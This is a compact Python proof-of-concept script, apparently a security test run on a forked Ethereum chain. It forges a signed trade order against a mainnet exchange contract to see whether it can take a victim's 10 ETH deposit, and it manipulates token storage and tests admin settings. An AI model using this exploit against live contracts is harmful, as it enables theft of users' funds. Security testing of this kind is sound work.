import os; os.environ['FP']='8613'
from pqr import *
X='0x8d12a197cb00d4747a1fe03395095ce2a5cc6819'; AD='0x1ed014aec47fae44c9e55bac7662c0b78ae61798'; V=Account.from_key(keccak(b'victim')); U=V.address.lower(); TH='0x'+'c7'*20; Z='0x'+'00'*20
g=lambda s,ar=():f.sc(X,s,ar); gi=lambda s,ar=():int(g(s,ar),16); bal=lambda a:int(f.rpc('eth_getBalance',[a,'latest']),16); S=f.rpc('evm_snapshot',[])
try:
    print('admin','0x'+g('admin()')[-40:],'levels',g('accountLevelsAddr()')[-40:],'ETH in contract',bal(X)/1e18); print('victim deposits 10 ETH',why(f.tx(U,X,cd('deposit()'),value=10**19))); print('forger deposits 1000 wei',why(f.tx(TH,X,cd('deposit()'),value=1000)))
    TK='0x6b175474e89094c44da98b954eedeac495271d0f'
    # order: victim gives 10 ETH, gets 1 raw unit of a token the forger deposits: use a throwaway token = the zero-value side DAI
    f.rpc('evm_setAccountBalance',[]) if False else None
    WH='0x'+'d8'*20; f.store(TK,'0x'+keccak(encode(['address','uint256'],[TH,2])).hex(),10**18); print('forger DAI',B(TK,TH)); print('approve/deposit',why(f.tx(TH,TK,cd('approve(address,uint256)',(X,10**18)))),why(f.tx(TH,X,cd('depositToken(address,uint256)',(TK,1000)))))
    exp=int(f.rpc('eth_blockNumber',[]),16)+100000; ARG=(TK,1,Z,10**19,exp,7); pk_=lambda:bx(X)+bx(TK)+w(1)+bytes(20)+w(10**19)+w(exp)+w(7); import hashlib; h=hashlib.sha256(pk_()).digest(); dig=keccak(b'\x19Ethereum Signed Message:\n32'+h)
    def trade(acct): q=Account.unsafe_sign_hash(dig,acct.key); return cd('trade(address,uint256,address,uint256,uint256,uint256,address,uint8,bytes32,bytes32,uint256)',(TK,1,Z,10**19,exp,7,U,q.v,w(q.r),w(q.s),1))
    s1=f.rpc('evm_snapshot',[]); print('wrong key',why(f.tx(TH,X,trade(K1)))[:80]); print('BEFORE forged order',why(f.tx(TH,X,trade(V))),'forger ETH credit',gi('balanceOf(address,address)',(Z,TH))/1e18,'withdraw',why(f.tx(TH,X,cd('withdraw(uint256)',(10**19,)))),bal(TH)/1e18)
    f.rpc('evm_revert',[s1]); s1=f.rpc('evm_snapshot',[]); print('stranger setting',why(f.tx(ANY,X,cd('changeAccountLevelsAddr(address)',(X,))))[:80]); print('SETTING admin points levels at the contract itself',why(f.tx(AD,X,cd('changeAccountLevelsAddr(address)',(X,)))))
    print('AFTER forged order',why(f.tx(TH,X,trade(V)))[:80]); b=bal(U); print('victim withdraws',why(f.tx(U,X,cd('withdraw(uint256)',(10**19,)))),(bal(U)-b)/1e18); print('token withdraw',why(f.tx(TH,X,cd('withdrawToken(address,uint256)',(TK,1000)))))
    print('admin gives up role',why(f.tx(AD,X,cd('changeAdmin(address)',(DEAD,)))),'then undo',why(f.tx(AD,X,cd('changeAccountLevelsAddr(address)',(Z,))))[:80])
    f.rpc('evm_revert',[s1]); print('other admin settings: fee take max?',gi('feeTake()')/1e18,'stranger trades posted on chain unaffected')
finally: print('back',f.rpc('evm_revert',[S]))
